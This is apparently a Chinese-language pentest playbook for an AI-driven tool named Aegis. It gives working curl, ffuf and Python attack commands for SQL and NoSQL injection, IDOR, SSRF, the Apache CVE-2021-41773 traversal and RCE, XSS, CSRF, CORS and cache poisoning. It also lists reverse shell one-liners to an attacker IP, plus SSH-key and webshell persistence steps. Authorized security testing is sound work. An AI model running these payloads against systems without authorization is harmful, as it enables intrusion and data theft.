# Web 安全测试参考手册 (Web Inspection Playbooks)
> 维护说明：本手册为 Aegis 通用战术参考，命令以本机 Kali 工具链实测为准；修改请同步 SKILL.md 索引与 docs/designs/60-常规渗透测试技能缺漏审计与参考库补全方案.md。

---

## SQL 注入 (SQL Injection) <a id="sqli-testing"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 1. 适用场景
- 接口包含动态查询或拼接参数（GET `?id=`, `?category=`, POST JSON/Form）；
- 响应报错包含：`SQL syntax`, `mysql_fetch`, `pg_query`, `ORA-`, `Unclosed quotation mark`。

### 2. 标准排查作业流 (SOP)
- 报错注入：触发类型转换或语法错误获取版本信息；
- 布尔盲注：比对 `AND 1=1` 与 `AND 1=2` 的响应差异；
- 延时注入：使用 `SLEEP(5)` 或 `pg_sleep(5)` 测定响应延迟。

```bash
# 报错与类型探测原型
curl -s "http://<TARGET_HOST>:<PORT>/api/items?id=1'" -H "Accept: application/json"

# MySQL 报错提取版本原型
curl -s "http://<TARGET_HOST>:<PORT>/api/items?id=1%20AND%20extractvalue(1,concat(0x7e,version()))"
```

### 3. 验证判据 (Oracle)
- 响应包含明确的数据库语法报错信息，或成功提取出数据库版本号。

### 4. 注意事项与限制
- 仅允许使用只读查询（`SELECT`），严禁执行 `DROP`、`UPDATE`、`DELETE` 或任何破坏性操作。

---

## 对象级越权访问 (IDOR / BOLA) <a id="idor-bola"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 1. 适用场景
- RESTful 接口包含资源标识符（`/api/<RESOURCE>/<ID>` 或 `?user_id=<ID>`）；
- 标识符为连续数字、自增 ID 或可枚举哈希。

### 2. 标准排查作业流 (SOP)
1. 记录正常请求的报文结构；
2. 移除 `Authorization`、`Cookie` 凭据重新发包；
3. 替换为其他用户的资源 ID 发包。

```bash
# 移除认证凭据直接访问私有资源
curl -s -i "http://<TARGET_HOST>:<PORT>/api/<RESOURCE>/<ID>" -H "Accept: application/json"
```

### 3. 验证判据 (Oracle)
- 状态码返回 `HTTP 200 OK`，且响应体包含属于其他主体的私有业务数据（如 `order_id`, `email`, `user_id`）。

### 4. 注意事项与限制
- 仅抽样 1~2 个样本证明越权存在即止，严禁大范围连续遍历。

---

## 服务端请求伪造 (SSRF) <a id="ssrf-testing"></a>
`[ExpeL Confidence: 2 | Hits: 1]`

### 1. 适用场景
- 接口接收外部 URL、图片地址或 Webhook（如 `url=`, `webhook=`, `target=`）。

### 2. 标准排查作业流 (SOP)
- 回环地址测试：`http://127.0.0.1:80`, `http://localhost`, `http://[::1]`；
- 内网元数据探测：`http://169.254.169.254/latest/meta-data/`。

```bash
# 探测回环接口
curl -s -X POST "http://<TARGET_HOST>:<PORT>/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:80/admin"}'
```

### 3. 验证判据 (Oracle)
- 响应包含本地管理界面回显或仅在内部监听的服务数据。

### 4. 注意事项与限制
- 证明存在后立即停止，不得用于扫描内部未授权网络。

---

## Apache 路径穿越与代码执行 (CVE-2021-41773/42013) <a id="apache-traversal"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 1. 适用场景
- HTTP 响应头含 `Server: Apache/2.4.49` 或 `Apache/2.4.50`；
- 配置了 Alias 别名目录（如 `/icons/` 或 `/cgi-bin/`）。

### 2. 标准排查作业流 (SOP)
- Apache 2.4.49: 使用单重编码 `.%2e` 或 `%2e%2e` 绕过路径归一化；
- Apache 2.4.50: 使用双重编码 `%%32%65%%32%65` 或 `%252e%252e`。

```bash
# 文件读取探测（必须带 --path-as-is）
curl -s --path-as-is "http://<TARGET_HOST>:<PORT>/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

# 命令执行探测 (POST cgi-bin)
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; id" \
  "http://<TARGET_HOST>:<PORT>/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh"
```

### 3. 验证判据 (Oracle)
- 文件读取：响应匹配 `root:.*:0:0:`；
- 命令执行：响应匹配 `uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)`。

### 4. 注意事项与限制
- curl 必须显式携带 `--path-as-is`，否则客户端本地会先行规范化路径；
- 仅允许执行只读命令（如 `id`, `whoami`）。

---

## 响应头与多层编码隐写分析 <a id="header-discovery"></a>
`[ExpeL Confidence: 2 | Hits: 1]`

### 1. 适用场景
- 响应头含自定义 Cookie（如 `Set-Cookie: URI=%2Fv%2F...`）或 `X-` 调试头；
- HTML 源码中包含注释（`<!-- ... -->`）或样式隐藏（`display:none`）。

### 2. 标准排查作业流 (SOP)
```bash
# 提取响应头 Cookie 与隐蔽路径
curl -s -I "http://<TARGET_HOST>:<PORT>/" | grep -iE 'set-cookie|x-'

# 多层解码管道 (Hex -> Base64 -> Plain)
echo -n "<ENCODED_HEX>" | xxd -r -p | base64 -d
```

### 3. 验证判据 (Oracle)
- 提取出可访问的有效子路径（如 `/v/<HASH>/`）或语义明文。

### 4. 注意事项与限制
- 多层解码必须按实际编码顺序逐层剥离（如先 `xxd -r -p` 还原字节再 `base64 -d`），顺序错误只会得到乱码而非明文；
- 解码结果需回源请求确认可访问性，仅解码成功不构成有效发现；
- 命令中的 `<ENCODED_HEX>` 需替换为实测字符串并去除多余空白，粘贴残留字符会直接导致解码失败。

---

## 站点语义与非模板命名词根路径化 <a id="site-clues"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 静态首页存在默认 `index.html` 遮蔽目录列表，常规全小写小字典未命中深层入口；
- HTML `<title>`、注释、`alt`/提示文本、非模板静态文件名（如特定语义前缀或长提示名）包含开发者/业务特征词。

### 2. 标准排查作业流 (SOP)
```bash
# 提取词根后保留原大小写、去重并同时探测目录与文件形态（严禁无依据全部强转小写）
for p in <TOKEN_ORIGINAL> <Token_Capitalized> <token_lower>; do
  for suffix in "" "/"; do
    code=$(curl -s -o /dev/null -w "%{http_code}" -m 5 "http://<TARGET_HOST>:<PORT>/${p}${suffix}")
    [ "$code" != "404" ] && echo "$code /${p}${suffix}"
  done
done
```

### 3. 验证判据 (Oracle)
- 发现返回 `200`/`301`/`302`/`401`/`403` 的非 404 路径（若返回 `301`，需跟进 `Location` 确认指向的子目录或新页面）。

### 4. 注意事项与限制
- 词根必须保留原始大小写与拼写，严禁无依据地把候选全部强转小写后再扫；
- 目录形态（`/${p}/`）与文件形态（`/${p}`）必须同时探测，只测一种形态会漏报；
- 每个词根仅派生少量大小写变体并去重，命中即停，不得对同一词根无限扩写变体。

---

## 嵌套静态目录索引递归探测 <a id="recursive-index"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- Web 目录返回简化 `Index of` 或逐级单个子目录链接，单层目录扫描难以穿透深层嵌套路径。

### 2. 标准排查作业流 (SOP)
```bash
# 同域受限深度递归抓站，拉取后直接筛出非目录页面叶子文件
timeout 45 wget -r -np -nH -l 10 -q --timeout=5 --tries=1 -P /tmp/crawl_out "http://<TARGET_HOST>:<PORT>/<SUBDIR>/"
find /tmp/crawl_out -type f ! -name "index.html*"
```
- 若站点存在重定向或过滤规则，改用 Python 标准库 `urllib.request` 对同源 `<a href>` 做 BFS 队列遍历，直到定位非目录叶子文件。

### 3. 验证判据 (Oracle)
- 发现深层子路径下的真实静态文件（配置、密钥哈希、备份归档等）。

### 4. 注意事项与限制
- 递归必须限定同域（`-np`）、限制深度（`-l 10`）并设置总超时（`timeout 45`），防止无限爬取；
- `wget` 被重定向或过滤规则阻断时，改用 Python 标准库 `urllib.request` 对同源 `<a href>` 做 BFS，禁止跨域抓取；
- 抓取结果须筛出非 `index.html*` 的叶子文件，仅命中目录页本身不构成发现。

---

## 异常挂起响应与大文件取证拉取 <a id="file-retrieval"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 从 Web 接口拉取可疑大文件（镜像、视频、加密卷、压缩包）时，普通 `curl` 全量 GET 请求挂起无响应、超时（`curl: (28)`）或空回显（`curl: (52) Empty reply`）；
- 目标服务具备反爬/流缓冲/Keep-Alive 异常或中间件长连接限制，但在 HTTP 响应头中声明了 `Accept-Ranges: bytes`。

### 2. 标准排查作业流 (SOP)
1. **轻量查头与能力识别**：
   ```bash
   curl -sI -m 5 "http://<TARGET_HOST>:<PORT>/path/to/file"
   ```
   记录 `Content-Length`（文件实际字节数 $L$）与是否存在 `Accept-Ranges: bytes`。
2. **单次全量范围拉取（优先）**：
   若支持 Range，优先发送单次全量范围请求，避免无范围头时的服务端流挂起：
   ```bash
   # 单次全量拉取（curl 开区间 `0-` 表示到文件末尾，避免依赖未赋值的 $CONTENT_LENGTH）
   curl -sS -m 60 -r 0- -o /path/to/dest "http://<TARGET_HOST>:<PORT>/path/to/file"

   # 或先取 CL 再闭合区间：CL=$(curl -sI -m 5 "<URL>" | awk 'tolower($1)=="content-length:"{print $2}' | tr -d '\r')，再 -r 0-$((CL-1))

   # 或使用 curl 原生断点范围重试
   curl -sS -m 60 -C - -o /path/to/dest "http://<TARGET_HOST>:<PORT>/path/to/file"
   ```
3. **完整性核验与实证落盘**：
   核验实际落盘文件大小必须严格等于 `Content-Length`，计算 SHA-256 并落盘为 `[E#]`。若大小为 0 或不匹配，严禁直接开展后续逆向分析。

### 3. 验证判据 (Oracle)
- 能力判据：`curl -sI -m 5` 响应含 `Accept-Ranges: bytes`，且范围请求返回 `206 Partial Content`；
- 成功判据：落盘字节数（`stat -c%s`）严格等于 `Content-Length`，且 SHA-256 已计算并落盘为 `[E#]`；
- 失败判据：落盘大小为 0 或与 `Content-Length` 不一致，视为拉取未完成，严禁据此开展后续逆向分析。

### 4. 注意事项与限制
- **严禁擅自推断 1KB 极小限制**：单次小范围探测成功（如 0-1023 返回 206）不代表服务端“只允许 1KB 传输”，切勿把个别超时过度概括为“限制 1KB”；
- **严禁手搓高并发碎包脚本**：严禁编写 Node.js/Python 脚本将数 MB 文件拆分为上万个 1KB 碎片进行并发请求或基准测速；
- **必须设置明确超时**：所有下载命令必须显式指定 `-m <秒数>`（如 `-m 30` 或 `-m 60`），防止因单次阻塞耗尽任务全局生命周期。

---

## 反弹 Shell 与命令通道建立 (Reverse Shell Playbook) <a id="reverse-shell"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已通过 RCE 触发命令执行，但目标为无回显盲注（Blind RCE）或需要建立持久审计通道；
- 宿主执行环境需建立监听（`nc -lvnp <LPORT>`）。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 经典 Bash 交互重定向 (推荐优先尝试)
bash -i >& /dev/tcp/<ATTACKER_IP>/<LPORT> 0>&1

# 2. 避免尖括号与 URL 编码冲突的 sh -c 包装
bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/<LPORT> 0>&1'

# 3. Python3 伪终端派生 (支持交互式特权提升)
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ATTACKER_IP>",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'

# 4. 经典 Netcat (带 -e 参数支持时)
nc -e /bin/bash <ATTACKER_IP> <LPORT>
```

### 3. 验证判据 (Oracle)
- 本地监听端口接收到连接，执行 `whoami` 或 `id` 获得有效命令行回显。

### 4. 注意事项与限制
- 触发前必须先在本端（`<ATTACKER_IP>` 可达的机器）执行 `nc -lvnp <LPORT>` 监听就绪；
- 注入点会截断 `<`、`>`、`&` 或引号等特殊字符时，优先使用第 2 条 `bash -c '...'` 包装形式或做 URL 编码；
- 按 Bash 直连 → Python3 伪终端 → `nc -e` 的顺序尝试，拿到带 `uid=`/`whoami` 回显即停止，不重复触发。

---

## RCE 落地后通道巩固与低延迟交互 (Channel Consolidation) <a id="channel-consolidation"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已通过 RCE 脚本（如网络套接字多次菜单交互、复杂的 Web 反序列化/多步注入等）取得主机单次命令执行能力；
- 每次通过原利用脚本发命令需要数秒至数十秒，后续需进行大量主机信息收集与提权排查，急需降低命令执行延迟，防止超时中断。

### 2. 标准排查作业流 (SOP)
1. **优先 SSH 公钥注入 (若目标 22 端口开放)**：
   测试端先准备专用密钥：
   ```bash
   [ -f ~/.ssh/id_ed25519 ] || ssh-keygen -t ed25519 -N "" -f ~/.ssh/id_ed25519
   PUBKEY=$(cat ~/.ssh/id_ed25519.pub)
   ```
   通过现有 RCE 单次执行植入命令：
   ```bash
   mkdir -p ~/.ssh && chmod 700 ~/.ssh && echo "$PUBKEY" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
   ```
   测试免密直连与提权基线：
   ```bash
   ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 -i ~/.ssh/id_ed25519 <USER>@<TARGET_HOST> "id"
   ```
   直连成功后，立即调用 `aegis_record_credential` 登记该 SSH 私钥与连接命令，后续所有命令执行全面切换为 `ssh` 原生直连。
2. **备选方案：极简反弹 Shell / 稳定交互中转**：
   若未开放 SSH 端口或防火墙阻断：
   - 出网正常时：在测试端使用 `nc -lvnp <PORT>` 监听，由目标触发一次性反弹 Shell；
   - 出网受限但 Web 目录可写时：写入极简单行 Webshell（仅用于受控执行，需防范公网暴露）。

### 3. 验证判据 (Oracle)
- SSH 通道：`ssh -o ConnectTimeout=5 -i ~/.ssh/id_ed25519 <USER>@<TARGET_HOST> "id"` 免密返回有效 `uid=` 回显；
- 备选通道：本端 `nc -lvnp <PORT>` 收到目标连接，或写入的单行 Webshell 经 HTTP 请求返回命令回显；
- 命令通道切换后，单条命令耗时降至秒级，且不再依赖原利用脚本。

### 4. 注意事项与限制
- **严禁循环调用高延迟脚本**：严禁在后续任务中为了写小文件或排查环境，连续执行 20 至 30 次高耗时（>5s/次）的前置利用脚本；
- **后台进程管道卫生 (`setsid` 脱离)**：通过 `popen` / Web RCE 拉起端口转发器或后台守护进程时，**严禁直接写 `cmd &`**（会继承父进程 stdout 管道把原服务卡死），必须使用 `setsid <cmd> </dev/null >/tmp/bg.log 2>&1 &` 彻底断流，并在拉起后立即回验原入口是否存活；
- 写入公钥前确保操作无损（使用 `>>` 追加，严禁 `>` 覆盖）。


---

## 客户端侧验证：XSS / CSRF / CORS <a id="xss-csrf-cors"></a>

> 无浏览器环境也能做「HTTP 层可判定」的验证；本机不依赖 headless 浏览器即可给出确定性结论。

### 1. 适用场景
- 搜索框、留言、个人资料、错误页、JSONP/回调参数等把用户输入回显到 HTML；
- 存在修改资料/转账/改密等状态变更接口，需判断是否有 CSRF 防护；
- API 返回 `Access-Control-Allow-Origin`，需判断是否可跨域读取。

### 2. 标准排查作业流 (SOP)

```bash
# 反射型 XSS：用唯一标记 + 探测字符集，确认「原样回显且未编码」
P='aegis<x>"'"'"'z'
curl -s -m 8 -G "http://<HOST>:<PORT>/search" --data-urlencode "q=$P" \
  | grep -o "aegis.\{0,20\}" | head -5

# 命中特征：< 与 > 原样出现（未变成 &lt; / &gt;），且落在 HTML 文本/属性/脚本上下文
# 上下文判定：响应中标记附近是 <div>..</div>（文本）、value="..."（属性）、<script>...</script>（脚本）
```

```bash
# 存储型 XSS：提交一次，再用「无 payload 的读取请求」确认持久化回显
curl -s -m 8 -X POST "http://<HOST>:<PORT>/comment" -d "text=<b>aegis_mark</b>"
curl -s -m 8 "http://<HOST>:<PORT>/comment/list" | grep -o "aegis_mark" | head -3
# 二次请求仍返回未编码标记 = 存储型候选；随后用最小可执行 payload 复核（alert/console 标记）
```

```bash
# CSRF：先取基线请求（含 Cookie/Token），再去掉 Token / 改 Referer 重放
curl -s -i -m 8 -b /tmp/cookies.txt -X POST "http://<HOST>:<PORT>/profile/update" \
  -d "email=aegis@example.com"
# 变体：删除 CSRF token 字段、把 token 置空、改 Origin/Referer 为第三方域
curl -s -o /dev/null -w '%{http_code}\n' -m 8 -b /tmp/cookies.txt -X POST \
  "http://<HOST>:<PORT>/profile/update" -d "email=aegis2@example.com" \
  -H 'Origin: http://evil.invalid' -H 'Referer: http://evil.invalid/'
# 判定：无 token 仍 200/302 且资料实际变更 = CSRF 防护缺失
```

```bash
# CORS：反射 Origin + 允许凭据 = 可跨域读取
curl -s -i -m 8 "http://<HOST>:<PORT>/api/me" -H 'Origin: http://evil.invalid' \
  | grep -Ei 'access-control-allow-(origin|credentials)'
# 危险组合：
#   Access-Control-Allow-Origin: http://evil.invalid
#   Access-Control-Allow-Credentials: true
# 再验证 null Origin 与子域后缀绕过：Origin: null / http://evil.<DOMAIN>
```

### 3. 验证判据 (Oracle)
- 反射型：payload 原样出现在响应中且位于可执行上下文，**并且**用最小可执行载荷（如 `<svg onload=...>`）复核仍有同样回显；
- 存储型：二次读取仍原样回显；
- CSRF：去掉 token/改 Origin 后状态变更接口仍成功，且变更可被后续查询证实；
- CORS：`ACAO` 反射任意 Origin 且 `ACAC: true`。

### 4. 注意事项与限制
- 「页面出现 payload」≠ XSS，必须确认未被 HTML 编码且上下文可执行；
- 无浏览器时不要声称「已弹窗」；结论写成「回显未编码 + 上下文可执行，具备 XSS 条件」并提供原始报文；
- CSRF 验证只能用无害字段（如邮箱标记），严禁改密码/删数据；
- CORS 只发 `GET/OPTIONS` 只读请求，禁止携带真实会话做写操作。

---

## 隐藏参数发现与参数污染 (Parameter Discovery & HPP) <a id="param-discovery"></a>
`[ExpeL Confidence: 2 | Hits: 0]`

### 1. 适用场景
- 接口只暴露少量参数（如 `?id=1`），但业务可能存在 `debug`/`admin`/`role`/`price` 等隐藏参数；
- 后端对重复参数、数组参数或 query/body 混合的取值规则不一致。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 建基线：同一请求连续两次，确认状态码/长度/哈希稳定
curl -s -m 6 "http://<HOST>:<PORT>/api/item?id=1" -o /tmp/param_base
curl -s -o /dev/null -w 'code=%{http_code} size=%{size_download}\n' -m 6 "http://<HOST>:<PORT>/api/item?id=1"
sha256sum /tmp/param_base

# 2) 参数名爆破：小字典 + 按基线长度过滤（burp-parameter-names.txt 约 6k 词）
ffuf -noninteractive -u "http://<HOST>:<PORT>/api/item?id=1&FUZZ=1" \
  -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc all -fs <BASELINE_SIZE> -t 10 -timeout 5 -of json -o /tmp/params.json

# 2b) 同端点参数面须覆盖 body / header / cookie 三轮（与 GET query 同为单端点一轮限额；各通道先取自身基线长度）
ffuf -noninteractive -u "http://<HOST>:<PORT>/api/item?id=1" -X POST -d 'FUZZ=1' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc all -fs <BASELINE_SIZE> -t 10 -timeout 5 -of json -o /tmp/params_body.json
ffuf -noninteractive -u "http://<HOST>:<PORT>/api/item?id=1" -H 'FUZZ: 1' \
  -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc all -fs <BASELINE_SIZE> -t 10 -timeout 5 -of json -o /tmp/params_header.json
ffuf -noninteractive -u "http://<HOST>:<PORT>/api/item?id=1" -b 'FUZZ=1' \
  -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -mc all -fs <BASELINE_SIZE> -t 10 -timeout 5 -of json -o /tmp/params_cookie.json

# 3) 命中候选必须复核：同一参数分别用 1 / test / 空值，确认响应差异不是“反射噪声”
for v in 1 test ''; do
  curl -s -o /tmp/p1 -w "v=$v code=%{http_code} size=%{size_download} " -m 5 \
    "http://<HOST>:<PORT>/api/item?id=1&<PARAM>=$v"
  sha256sum /tmp/p1 | cut -c1-12
done
```

```bash
# 4) 参数污染：观察后端取 first / last / array / 拼接 的规则
curl -s "http://<HOST>:<PORT>/api/item?id=1&id=2" | head -c 300
curl -s "http://<HOST>:<PORT>/api/item?id[]=1&id[]=2" | head -c 300
curl -s -X POST "http://<HOST>:<PORT>/api/item?role=user" -d 'role=admin' | head -c 300
curl -s "http://<HOST>:<PORT>/api/item?id=1" -H 'X-Forwarded-For: 127.0.0.1' | head -c 300

# 5) 类型混淆（PHP/JS 弱类型常见）
#    ?qty=1  ->  ?qty[]=1 / ?qty=1e2 / ?qty=0 / ?role=0 / ?debug=true
```

### 3. 验证判据 (Oracle)
- 参数命中：加入该参数后返回**业务字段/数据量/权限**发生变化，且用另一个值可复现；
- 参数面完整性：header/cookie 中的隐藏参数命中同属参数面结论，须与基线哈希（`sha256sum`/`size_download`）比对并对同参数换值复现，不得只凭状态码变化定性；
- 污染命中：同一语义参数在 query/body 各取一个值时，业务采用的值与校验采用的值不一致（如按 1 计价、按 0 校验）；
- 仅“多了一个反射字段”不算漏洞。

### 4. 注意事项与限制
- 先用 `-fs` 基线过滤，再人工复核；反射型参数会造成大量假阳性；
- 修改价格/数量/角色类参数时只用测试账号与测试商品，**禁止影响真实数据**；
- 同端点参数爆破不超过一轮；命中即停，换下一个端点。

---

## Host 头投毒与缓存投毒 (Host Header & Cache Poisoning) <a id="host-header-cache"></a>
`[ExpeL Confidence: 2 | Hits: 0]`

### 1. 适用场景
- 站点生成绝对 URL（密码重置链接、邮件模板、跳转 `Location`、`<script src>`）；
- 响应头出现 `X-Cache`/`Age`/`CF-Cache-Status`/`Via`，说明前面有缓存层。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 反射探测：用唯一标记替换 Host / 代理头，看是否进入响应
for h in "Host: aegis-probe.invalid" "X-Forwarded-Host: aegis-probe.invalid" \
         "X-Host: aegis-probe.invalid" "Forwarded: host=aegis-probe.invalid"; do
  echo "== $h"
  curl -s -m 6 "http://<HOST>:<PORT>/" -H "$h" | grep -o 'aegis-probe.invalid' | head -3
done

# 1b) 重复 Host 头（参考首选手法）：curl 会合并/丢弃重复 Host，必须改用 nc/Repeater 原始报文
printf 'GET /?cb=aegis1 HTTP/1.1\r\nHost: <REAL_DOMAIN>\r\nHost: aegis-probe.invalid\r\nConnection: close\r\n\r\n' | nc -w 5 <HOST> <PORT>

# 2) 密码重置投毒：只用自己账号，确认邮件链接里的域名
curl -s -m 8 -X POST "http://<HOST>:<PORT>/forgot-password" \
  -H "Host: <OWN_COLLAB_DOMAIN>" -d "username=<OWN_USER>" -o /tmp/reset.txt
grep -iE 'http|token|reset' /tmp/reset.txt | head -5
# 若邮件由目标发出：检查自己的邮箱/回调域名是否收到带 token 的链接

# 2b) Host 被白名单校验时：保留合法 Host，仅注入 X-Forwarded-Host（先只发 override 头确认是否生效）
curl -s -m 8 -X POST "http://<HOST>:<PORT>/forgot-password" \
  -H "Host: <REAL_DOMAIN>" -H "X-Forwarded-Host: <OWN_COLLAB_DOMAIN>" -d "username=<OWN_USER>" -o /tmp/reset_xfh.txt
grep -iE 'http|token|reset' /tmp/reset_xfh.txt | head -5

# 3) 缓存探测与投毒（必须带 cache-buster，禁止污染生产缓存）
curl -sI -m 6 "http://<HOST>:<PORT>/" | grep -iE 'x-cache|age|cf-cache|via|cache-control'
CB=$RANDOM
curl -s -m 6 "http://<HOST>:<PORT>/?cb=$CB" -H 'X-Forwarded-Host: aegis-probe.invalid' -D /tmp/h1 -o /tmp/b1
grep -iE 'x-cache|age|aegis-probe' /tmp/h1 /tmp/b1 | head -10
# 去掉注入头再请求同一 cb，若仍返回注入内容（X-Cache: hit）即缓存被污染
curl -s -m 6 "http://<HOST>:<PORT>/?cb=$CB" -D /tmp/h2 -o /tmp/b2
grep -iE 'x-cache|age|aegis-probe' /tmp/h2 /tmp/b2 | head -10
```

### 3. 验证判据 (Oracle)
- 反射：响应中出现完整可控域名，且落在绝对 URL/跳转目标/脚本引用中；
- 密码重置：自己账号收到的重置链接域名变为可控域名（或回调收到 token）只是候选；**最高判据**是用自己账号的 token 在**合法域**完成一次重置（改回自己的已知口令），证明 token 真实有效；
- 缓存：带注入头的请求得到 `X-Cache: hit`，且**不带注入头的同 URL** 仍返回注入内容；再用**无 Cookie 的另一会话**（如不带 `-b` 的新 `curl`）请求同 URL 仍拿到投毒响应，才算缓存被污染。

### 4. 注意事项与限制
- 密码重置只测**自己的账号**；严禁向他人邮箱触发重置；
- 缓存投毒必须用 `?cb=<随机>` 隔离，验证后停止；不要对共享缓存做持久污染；
- 目标可能只信任 `Host` 不信任 `X-Forwarded-Host`，需逐个头单独验证；Host 有白名单时先试「合法 Host + `X-Forwarded-Host`」组合；
- 若响应有 `Vary: Host` 或 `Cache-Control: private/no-store`，通常不可投毒，立即止损；
- 响应带 `Set-Cookie` 的端点通常禁缓存，遇到即换不设 Cookie 的端点；
- 缓存 TTL 可能很短，结论只在当次复投有效期内成立，禁止写成「持久污染」。

---

## NoSQL 注入 (NoSQL Injection / MongoDB) <a id="nosql-injection"></a>
`[ExpeL Confidence: 2 | Hits: 0]`

### 1. 适用场景
- 接口接收 JSON（`Content-Type: application/json`）或 Express 风格 `?user[$ne]=` 括号参数；
- 后端把 `req.body` / query 直接拼进 Mongo 查询（`db.users.find(req.body)`），登录/查询/筛选接口最常命中。

### 2. 标准排查作业流 (SOP)

```bash
# 0) 基线：正常错误口令的响应（状态码/长度/是否有 Set-Cookie）
curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/api/login" \
  -H 'Content-Type: application/json' -d '{"username":"probe","password":"probe"}' > /tmp/nosql_base.txt
grep -Ei '^HTTP|set-cookie|invalid|error' /tmp/nosql_base.txt | head

# 1) JSON 运算符注入（认证绕过）
for body in \
  '{"username":"admin","password":{"$ne":""}}' \
  '{"username":{"$ne":""},"password":{"$ne":""}}' \
  '{"username":{"$gt":""},"password":{"$gt":""}}' \
  '{"username":{"$regex":"^admin"},"password":{"$ne":""}}' \
  '{"username":{"$in":["admin","root"]},"password":{"$ne":""}}' \
  '{"username":{"$nin":["nobody"]},"password":{"$exists":true}}' \
  '{"$or":[{"username":"admin"},{"role":"admin"}]}' \
  '{"$and":[{"username":"admin"},{"password":{"$ne":""}}]}'; do
  echo "== $body"
  curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/api/login" \
    -H 'Content-Type: application/json' -d "$body" | head -8
done

# 2) 表单括号注入（Express qs 解析）
curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/login" \
  --data-urlencode 'username[$ne]=x' --data-urlencode 'password[$ne]=x' | head -10
curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/login" \
  --data-urlencode 'username[$regex]=^admin' --data-urlencode 'password[$ne]=x' | head -10

# 3) 无凭据检测：筛选接口返回“全部”而非基线子集
curl -s -m 8 "http://<HOST>:<PORT>/api/items?category=Gifts" -o /tmp/n1
curl -s -m 8 "http://<HOST>:<PORT>/api/items?category[\$ne]=Gifts" -o /tmp/n2
wc -c /tmp/n1 /tmp/n2; head -c 300 /tmp/n2
```

盲注/正则枚举（用长度或哈希与基线比较，避免把整库拉回）：

```python
import requests
url = "http://<HOST>:<PORT>/api/login"
baseline = requests.post(url, json={"username": "admin", "password": "wrong"}, timeout=5)
chars = "abcdefghijklmnopqrstuvwxyz0123456789_"
prefix = ""
while len(prefix) < 24:
    for c in chars:
        r = requests.post(url, json={"username": "admin",
                                     "password": {"$regex": f"^{prefix}{c}"}}, timeout=5)
        if len(r.text) != len(baseline.text) or r.status_code != baseline.status_code:
            prefix += c
            print("prefix:", prefix)
            break
    else:
        break
```

`$where`（仅当服务端启用 JS 执行时；现代 Mongo 常默认关闭；**项目经验，extracted 参考库无对应内容**）：
```bash
curl -s -m 8 -X POST "http://<HOST>:<PORT>/api/login" -H 'Content-Type: application/json' \
  -d '{"$where":"this.password.length == 8"}'
```

### 3. 验证判据 (Oracle)
- 认证绕过：返回 `200` + `Set-Cookie`/会话，或响应体出现目标用户名/数据；
- 检测：`[$ne]`/`[$regex]` 返回的记录数明显多于基线（如“全部”而非子集），且再换一个值可复现；
- 盲注：同一前缀字符的两次请求响应稳定，换字符后稳定变化；**仅报错一次不算**。

### 4. 注意事项与限制
- 先确认 `Content-Type`：JSON 体走运算符对象，表单/query 走 `[$ne]` 括号，两者不要混用；
- 后端若把输入强转字符串（如 `String(req.body.password)`），对象会被转成 `[object Object]` 导致注入失效——先看源码/回显再判断；
- 前端路由常经 Joi/Yup/Zod schema 校验会挡掉对象型参数，应直接测试**原始 API 端点**，不得在经前端校验的入口上下「不可注入」结论；
- `mongo-sanitize`/Zod/Joi 会剥掉 `$` 开头字段或拒绝对象，遇到即换“字符串拼接型”语法注入思路；
- `$where` 可能造成 CPU 占用：**禁止**写 `while(true)`/`sleep` 类 payload；
- 只测读路径；`$set`/`$unset`/`$rename` 等写运算符严禁使用；
- 正则盲注每轮限制字符集与长度（≤24），命中即停，不整库导出。
